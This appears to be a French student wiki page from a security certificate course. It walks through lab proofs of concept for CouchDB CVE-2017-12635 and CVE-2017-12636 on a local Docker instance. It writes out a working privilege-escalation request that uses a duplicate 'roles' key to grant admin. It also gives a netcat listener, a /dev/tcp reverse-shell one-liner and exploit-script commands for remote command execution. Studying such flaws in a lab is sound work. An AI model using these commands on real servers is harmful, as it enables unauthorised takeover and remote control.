# ****Welcome to the Etude_Faille_CVE_12635_12636 wiki!****

Etude de cas dans le cadre du certificat SEOC 2020/2021 

****PoC de CVE-2017-12635 (Apache CouchDB 1.7.0 / 2.x <2.1.1) - Escalade de privilèges à distance****
réalisé par: 
- julien.roussely@sfr.fr 
- couliou.yannick@gmail.com 
- julien.raoux64@sfr.fr
- guillaume.clavel@laposte.net

## Etape 0 : Mise en place de l'environnement de travail
### Travail sécurisé via une box Vagrant
 `viardots /ensimagsecu` sur PC Ensimag via connection SSH
### Téléchargement depot GITHUB depuis la machine virtuelle
   https://github.com/Guillaumeclavel/Etude_Faille_CVE_12636  
   ![Telechargement](./images/Capture1_telechargement.PNG)
   /!\ Mise en place d'un dépôt public pour faciliter l'accès  
### Extraction et positionnement du répertoire de travail  
Extraction de l'archive dans le repertoire ****Home****
![Extract](./images/Capture2_Extract.PNG) 
## Etape 1) Lancement du docker serveur "couchdb"
### Via le docker-compose
Avec la ligne de commande de suivante`docker-compose up`  
![DockerCompose](./images/Capture3_Docker_compose_lancement.PNG)
### Alternative en ligne de commande
Ici version 1.6.1, toujours sur le port 5984
`docker container run -d --name couchdb-sandbox -p 5984:5984 couchdb:1.6.1`
### Vérification de la création du serveur
- Statut du container  ![Status_Docker](./images/Status_Docker.PNG)
- Ou, en ligne de commande via CURL
`curl -X GET http://localhost:5984`
    >   Retour du site   
   Tuto Curl disponible ici -> https://curl.se/docs/httpscripting.html  
- Ou via l'interface "Futon" via le navigateur 
    `http://127.0.0.1:5984/_utils/`
    >    Futon permet d’exploiter toutes les fonctionnalités de CouchDB et rend aisée l’utilisation des fonctionnalités avancées.
    À l’aide de Futon, nous pouvons créer et détruire des bases de données, consulter et éditer des documents, créer et parcourir les vues MapReduce et déclencher la réplication entre les bases de données.
    Pour accéder à Futon depuis votre navigateur web, allez sur :
    
    ![Futon](./images/Capture4_Couch_DB_Verification_BonFonctionnement.PNG)

## Etape 2 : Escalade de Privilege {Mise en en évidence de la faille 12635}
### Vérification des bases de données créées:
`curl -X GET http://localhost:5984/_all_dbs`
 >   Ligne de commande permettant de voir toutes les bases de données créées
### Création d'une nouvelle base `records`:
`curl -X PUT http://localhost:5984/records`  
 >   Via la ligne de commande précédente, on peut voir que la BDD "records" a été créé
### Mise en place de la configuration Base de donnée administrée: 
`curl -X PUT http://localhost:5984/_config/admins/admin -d '"admin"'`  
    >   Par défaut, pas de compte "admin". La ligne de de commande au dessus, active la création d'un administrateur avec le log : admin, mdp : admin 
### Creation d'une base sous cette nouvelle configuration :
- Sans l'identification ADMIN :
    `curl -X PUT http://localhost:5984/new_records`
    >   Pas bon car par le bon compte utilisateur.
- Avec l'identification ADMIN :
    `curl -X PUT http://admin:admin@localhost:5984/new_records`
    > Ligne de commande fonctionnelle car utilisation du compte admin.
### Démonstration l'escalade de privilège sous CouchDB 1.6.1
- Ajout d'un nouvel utilisateur, sans droit particulier  

    `curl -X PUT http://localhost:5984/_users/org.couchdb.user:guest \  `    
    `    -H "Accept: application/json" \`    
    `    -H "Content-Type: application/json" \`  
    `    -d '{"name": "guest", "password": "guest", "roles": ["_admin"], "roles": [], "type": "user"}'`
    > Exploitation de la Faille 12635 => 2 "roles" déclarés pour l'utilisateur guest avec le premier `"_admin"`
- Tentative de suppression de la base de données créée précédement, sans identifiant :   
    `curl -X DELETE http://localhost:5984/new_records`
    > Ne fonctionne pas car pas de droit.
- Tentative de suppression de la base de données, sous identification  'guest'  
    `curl -X DELETE http://guest:guest@localhost:5984/new_records`  
    > La base de donnée est supprimée ! Le compte "guest" possède le "rôle" `"admin` !  

****Un utilisateur mal intentionné peut donc "outre passer" les restrictions souhaitées par l'administrateur**  
 **>     Escalade de privilège****

## Etape 3 : A partir de ce nouveau privilège, exploitation de la faille 12636
L'objectif de la faille est de montrer que l'on peut lancer des commandes "shell", à partir du serveur.
On va chercher à mettre en évidence cette faille via 3 modes : 
1) *Command Curl*
2) *Script python, avec commande simple "ip" or "ifconfig"*
3) *Script python avec tentative de shell reverse*

###0) Principe de la   Mise en place d'observateur : 
-   Mécanisme recherché  
>   On cherche à détourner une fonctionnalité de *Couchdb*, qui autorise la définition de son propre language pour générer ses fonctions de BDD NoSQL *MAP/REDUCE*.
    Le principe de la faille 12636 est de détourner cette fonctionnalité, pour déclarer des taches "shell", et les executer lors de l'appel à ces fonctions.  
    (javascript, coffeescript, cmd ==> Commande shell)
    ![Language_declaré](./images/Declaration_language_BDD.PNG)
    Pour valider cette fonctionnalité, l'idée est de venir créer une communication avec une autre machine.
-   Mise en place d'un ****Port**** pour l'écoute    
    Sur un nouveau terminal, on lance la commande suivante:   
    `nc -lvvp 1420`  
    ![ecoute](./images/Capture6_EcoutePort1420.PNG)
    > Ce nouveau terminal sera à l'écoute du port `1420` sur la machine virtuel
-   Vérification de la configuration de notre *VM*    
    Avec la commande : `sudo netstat -tunlp`  
    ![SocketAnalyse](./images/Capture5_Analyse_Port_Communication.PNG)
    > On observe que le programme Python écoute le port 6080  
    L'adresse locale 0.0.0.0:1420 est bien sur écoute protocole tcp et tcp6  
    le docker contenant "couchDB" écoute sur le port 5984

###1)   Tentative via ligne de commande *Curl*  
-    En ligne de commande CURL  
    ![Command_Curl](./images/CaptureEcran_Command_Curl.PNG)  
    
Envoyer via une commande shell l'information "ifconfig" sur l'adresse ip/port précisé
--> On remarque que le commande, n'est pas comprise 
###) Command sur la base script PYTHON
Sur des fonctions simple IP par exemple
On se place dans le repertoire suivant et on lance `code .` 
![LancementPython](./images/Capture7_Python.PNG)

on lance un terminal depuis code
![TerminalPython](./images/Capture7_Python_terminal.PNG)  
L'objectif est de démontrer que l'on peut introduire des commandes shell
la commande ici lancée est la suivante : `python3 Exploit_12636.py --priv -c "ip" http:\\localhost:5984`  
![TerminalPython](./images/Capture8_Result_Python.PNG)
>> On voit que dans la fenetre de commande couchDB, la commande ip est excecuté, heureusement n'est pas transmis à l'IP attaquant
'
###) Command sur la base script PYTHON : reverse shell
Le principe du reserve shell est que l'assaillant est accès directement à une interface shell depuis son poste :

La commande shell suivante sur la machine host : `sh -i >& /dev/tcp/0.0.0.0/1420 0>&1`, 
ouvre un accès shell, avec des commandes déclarées depuis l'adresse IP /port déclaré (ici 0.0.0.0/1420), mais executé sur la machine host.
Un assaillant ayant introduit cette commande sur un serveur, et écoutant l'adresse déclaré pourra lancer depuis son poste, tout type de comamnde. 
Exmple mis en place sur la VM : 
![Reserve shell](./images/Capture7_Python.PNG)
On lance la commande suivante depuis terminal "Code", ayant au préalable ouvert une fenetre commande écoutant le port 1420
`python3 exp.py http://localhost:5984 1.6 127.0.0.1 1420`
![Reserve shell](./images/Test_function.PNG)

Sur des fonctions simple IP par exemple
